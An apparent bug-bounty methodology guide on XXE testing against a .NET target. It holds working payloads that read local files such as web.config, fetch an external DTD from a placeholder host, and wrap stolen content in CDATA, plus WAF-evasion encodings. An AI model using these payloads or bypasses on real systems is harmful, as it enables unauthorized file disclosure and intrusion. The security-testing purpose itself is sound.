# XXE — hands-on, in ladder order

Written 2026-11-25 off the back of the Aspira .NET lane (153 requests, no finding, every
surface attributed). Run these yourself in order. **Do not skip to stage 3 — that is the
mistake the whole class is built on.**

KB to read alongside, in your own tree:
- mechanics → `~/kb/ref/web/server-side/XXE/01-fundamentals/xml-dtd-entities-primer.md`
- making a JSON API parse XML → `.../02-discovery/content-type-pivots.md`
- finding it → `.../02-discovery/finding-xxe.md` · checklist → `.../checklist.md`
- zero egress → `.../03-exploitation/local-dtd.md` + `payloads/local-dtd-list.txt`
- error-based → `.../03-exploitation/error-based.md`
- no DOCTYPE allowed → `.../03-exploitation/xinclude-and-no-doctype.md`
- WAF → `.../04-bypasses/encoding-and-charset.md` · `.../06-waf-filter-bypass.md` · `payloads/waf-bypass-payloads.txt`
- uploads (SVG/DOCX/XLSX) → `.../File-Upload/04-exploitation/xxe-via-upload.md`

---

## How the processing actually works

An XML document can declare a **DTD** (Document Type Definition) in its prolog, and a DTD can
declare **entities** — named macros the parser substitutes at parse time.

```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY hello "world"> ]>     <!-- internal entity: pure string macro -->
<r>&hello;</r>                                <!-- parser emits: <r>world</r> -->
```

Change the entity to a **SYSTEM** entity and the parser is told to go *fetch* the value:

```xml
<!DOCTYPE r [ <!ENTITY x SYSTEM "file:///etc/hostname"> ]>
<r>&x;</r>
```

That fetch is the whole vulnerability. The parser is doing exactly what it was asked;
the bug is that the application let you write the DTD.

**Parameter entities** (`%name;`) are the version that works inside the DTD itself, which is
what you need for blind and error-based variants:

```xml
<!DOCTYPE r [
  <!ENTITY % d SYSTEM "http://you/evil.dtd">   %d;
]>
```

### Who resolves what — this decides whether the lane exists
| stack | component | resolves external entities? |
|---|---|---|
| .NET | `XmlDocument` / `XmlTextReader` | **yes** on old framework; `DtdProcessing=Prohibit` by default since 4.5.2 |
| .NET | `XmlSerializer` | reads via an `XmlReader` — **vulnerable if that reader allows DTDs** |
| .NET | **`DataContractSerializer`** | **no — never resolves external entities.** Dead end for XXE |
| .NET | `XmlMediaTypeFormatter` (Web API) | DCS by default; `XmlSerializer` only if `UseXmlSerializer=true` |
| Java | SAX / DOM / StAX | **yes** unless `FEATURE_SECURE_PROCESSING` / `disallow-doctype-decl` is set |
| Python | `xml.etree` | no external fetch; `lxml` resolves network entities unless `resolve_entities=False` |

⇒ **fingerprint the serializer before you grind payloads.** On Aspira, `schemas.datacontract.org`
+ `i:nil` in a response identified DCS, which caps the lane regardless of routes.

---

## The ladder — run it in this order

### Stage 0 — find a body-taking endpoint
Any POST/PUT. Recover real routes from the app's own bundles, never by guessing
(51 guessed route names on Aspira found zero; one archived bundle gave 15).

### Stage 1 — the content-type pivot
Send the endpoint's **normal** payload shape, then re-send under each of:
`text/xml` · `application/xml` · `application/xml; charset=utf-8` · `text/xml; charset=utf-8` ·
`application/soap+xml` · a **nonsense** content type.
Read the *differences*, not the codes:
- a nonsense CT → **415** means a Web API / content-negotiating pipeline (good sign)
- **no 415 anywhere** means plain MVC or a framework that ignores the body
- `Accept: application/xml` on a **nonsense route** is a free read-only detector: an XML error
  body means an XML formatter is registered; an HTML error page means it is not

### Stage 2 — PROVE A PARSER RAN  ← the gate everyone skips
Send the **same** request twice, identical but for the body:
1. well-formed XML
2. **malformed** XML (unclosed tag, stray `<`)

Then byte-compare. Different → a parser read it, continue. **Byte-identical → nothing parsed
it, and stages 3–4 are meaningless.** Also compare against an **empty body**: if well-formed,
malformed and empty are all the same response, the body is being discarded outright.

### Stage 3 — DTD processing, with zero egress and zero risk
Before any `file://` or any callback, send an **internal entity canary**:
```xml
<!DOCTYPE r [ <!ENTITY c "RZYUXCANARY"> ]><r>&c;</r>
```
If `RZYUXCANARY` appears in the response, the parser is processing your DTD. No network, no
file, nothing to explain to a triager. If it does not expand, DTDs are off — go to XInclude.

### Stage 4 — read something, in the order that pays
1. **in-band**: `<!ENTITY x SYSTEM "file:///etc/hostname">` with `&x;` echoed back
2. **error-based**: point an entity at a path that cannot exist and read the parser's exception
3. **local-DTD reuse**: redefine a parameter entity inside a DTD that already ships on the box
   — *works with no outbound network at all*, which matters because many programs exclude
   blind SSRF without impact (Aspira does, verbatim)
4. **OOB** last, and only to confirm reachability — a pingback alone is often worth nothing

### Stage 5 — when DOCTYPE is blocked
`XInclude` needs no DOCTYPE at all:
```xml
<r xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/hostname" parse="text"/></r>
```

---

## WAF work — map the matcher, don't brute it

The Aspira edge rule is a worked example. Method: hold one route constant and fire **single
tokens**, one per request, with a harmless `<a>1</a>` as the angle-bracket control.

Result there: `<!DOCTYPE`, `<!ENTITY`, `<?xml ` and `xmlns=` → `403`/118 B/`awselb`; while
`<! DOCTYPE` (one space), bare `xmlns`, `<!-- c -->`, `<!x>`, `<?x>` and `<a>1</a>` → the
origin. ⇒ a **literal substring matcher**, and it keys on the **body** (the same `text/xml`
header with a non-XML body sailed through).

Bypasses that followed, in increasing order of power:
1. a space or comment inside the token — beats a naive literal matcher
2. a **declaration-less** document — nothing for `<?xml` to match
3. ⭐ **UTF-16 with a BOM** — the bytes the rule looks for are not present in a UTF-16 stream,
   and .NET honours the BOM via `Request.ContentEncoding`. This delivered a full
   DOCTYPE+ENTITY to the application.

**And then it still wasn't a finding**, because stage 2 failed behind the WAF. Keep that
attached to the technique: beating a filter proves the filter is weak, not that a bug exists.

---

## The two attribution rules that kept this lane honest

1. **`403` / 118 B / `server: awselb/2.0` is the EDGE answering.** It is *unmeasured* for the
   origin — not a negative. The header's presence or absence is the test.
2. **A `405` precedes formatter selection.** A GET-only route tells you nothing about how it
   would parse a body, so never record it as "XML not accepted".

## Where XXE actually lives on targets like this
File **upload** intake, not JSON endpoints: `.docx`/`.xlsx` are ZIPs of XML, SVG is XML, and
SAML assertions are XML. Aspira's `residencyProofVerifyRepHandler` accepts **Word and Excel** —
that is the live lane, and it is blocked only by needing an account.

---

# Advanced — the parts the Aspira lane did NOT reach, and why

Added 2026-11-25 after an honest audit: the lane sent **UTF-16 and nothing else** for
obfuscation, and **zero** CDATA. Here is the material, with where each piece belongs on the
ladder — because firing stage-4 tricks before stage 2 clears is the classic waste.

## 1. CDATA exfiltration — a stage-4 WRAPPER, not a discovery technique

**The problem it solves.** You have entity resolution working and you read a file — but the
file contains `<` or `&`. The parser now chokes on your own loot: *"content is not allowed in
prolog"*, or the entity simply fails to expand. Any `web.config`, any `.xml`, any source file
hits this immediately.

**The fix.** Make the file content land *inside* a `CDATA` section, where markup is not parsed.
You cannot write `<![CDATA[&file;]]>` directly — entities are not expanded inside a literal
CDATA block — so you assemble the wrapper from **parameter entities**, which *are* expanded
while the DTD is being read:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % start "<![CDATA[">
  <!ENTITY % file  SYSTEM "file:///c:/inetpub/wwwroot/web.config">
  <!ENTITY % end   "]]>">
  <!ENTITY % all   "<!ENTITY fin %start;%file;%end;>">
  %all;
]>
<r>&fin;</r>
```

Reading order: `%all;` is expanded while parsing the DTD, which *defines* a new general entity
`fin` whose value is `<![CDATA[` + the file + `]]>`. Then `&fin;` in the body emits the file
inside a CDATA section and the parser never tries to interpret its angle brackets.

⚠️ **Needs the three parameter entities to come from an EXTERNAL DTD on most parsers** — many
reject parameter entities in an internal subset being used that way. So host `%start`/`%end` on
your own DTD and pull it in, or use the error-based route instead.

⛔ Prerequisite: **stage 3 must already pass** (your internal-entity canary expanded). CDATA
solves a *transport* problem with loot you can already reach. On Aspira rung 0 never cleared,
so this was correctly never sent.

## 2. Obfuscation ladder — ordered by what the filter actually is

First **classify the filter**, then pick the family. Fire single tokens on one constant route
with a harmless `<a>1</a>` as the angle-bracket control.

| if the filter is… | the family that beats it |
|---|---|
| literal substring on the token | whitespace/comment inside the token: `<! DOCTYPE`, `<!--x--><!DOCTYPE` |
| literal, byte-oriented | **charset change** — the bytes it wants are absent: `UTF-16` (+BOM), `UTF-7`, `UTF-32`, `IBM037`/EBCDIC |
| normalises then matches | **overlong UTF-8** of the token characters, `%c0%ae`-style |
| matches the prolog | **declaration-less** document — no `<?xml` to find |
| matches `DOCTYPE` only | **XInclude** — needs no DOCTYPE at all |
| matches entity syntax | **parameter-entity indirection**: define the payload in an external DTD, reference `%p;` |
| matches `SYSTEM` | `PUBLIC "-//x//y" "file:///…"` — same fetch, different keyword |
| content-type allow-list | `application/soap+xml`, `text/xml`, `+xml` suffixes, or no CT at all with `Accept:` |

**UTF-7 is the one most often forgotten**, and it is the natural partner to UTF-16 against a
byte matcher:
```
Content-Type: text/xml; charset=utf-7
+ADw-?xml version+AD0-"1.0" encoding+AD0-"UTF-7"?+AD4-
+ADw-!DOCTYPE r +AFs- +ADw-!ENTITY x SYSTEM "file:///etc/hostname"+AD4- +AF0-+AD4-
+ADw-r+AD4-+ACY-x+ADs-+ADw-/r+AD4-
```
⚠️ **The parser must honour the charset you declare.** .NET honours a BOM via
`Request.ContentEncoding`; UTF-7 support is removed in .NET Core/5+. Test with a canary before
building a real payload on it.

⛔ **The trap, learned here the expensive way:** a bypass proves the filter is weak, not that a
bug exists. The Aspira UTF-16 body bypass delivered a full `<!DOCTYPE`/`<!ENTITY>` to the
application — and the application **still discarded the body**. Always re-run the stage-2
well-formed/malformed pair *after* a successful bypass, before celebrating.

## 3. Reading the implementation instead of guessing it

This is what separates "no XXE found" from "no XXE exists here".

**.NET, by construction:**
- `XmlMediaTypeFormatter` (Web API) → builds its reader with **`DtdProcessing.Prohibit`** and
  uses **`DataContractSerializer`** unless `UseXmlSerializer = true`. **DCS never resolves
  external entities.** ⇒ a Web API XML endpoint is closed by default, and the question is only
  whether the deployment overrode it.
- `XmlSerializer` → reads via whatever `XmlReader` the caller supplies. **This is the
  vulnerable one** when that reader allows DTDs.
- Framework ≥ 4.5.2 defaults `XmlDocument`/`XmlTextReader` to `DtdProcessing.Prohibit`;
  older targets do not.

**So the three things worth going after, in order:**
1. **Their `web.config`** — `targetFramework`, any `<XmlReaderSettings>`, custom formatter
   registration, `UseXmlSerializer`. On Aspira this is still **UNMEASURED**: the edge 403s
   `.config` with a *decoded-substring* matcher and 13 path families were beaten.
   ⇒ the untried family is **path-side** encodings (UTF-7/UTF-16 in the path, IIS-specific
   forms beyond `::$DATA`). The UTF-16 win above is a **body** bypass and does not transfer.
2. **The error body's namespace** — `schemas.datacontract.org` + `i:nil=` identifies DCS in one
   request, for free, read-only. An `XmlSerializer` pipeline looks different.
3. **The assemblies** — a `.pdb`, a `/bin/` listing or a decompilable DLL settles
   `UseXmlSerializer` outright. Worth one existence sweep.

## 4. Where this class actually pays — go here first next time
Not JSON endpoints. **File-format intake**, because the parser is guaranteed:
`.docx`/`.xlsx`/`.pptx` (ZIP of XML — swap `[Content_Types].xml` or `document.xml`), **SVG**,
`.xml` imports, SAML assertions, RSS/OPML, and anything with an XSLT transform.
KB: `~/kb/ref/web/server-side/XXE/05-advanced/file-format-xxe.md`,
`payloads/file-format-recipes.md`, `.../File-Upload/04-exploitation/xxe-via-upload.md`.
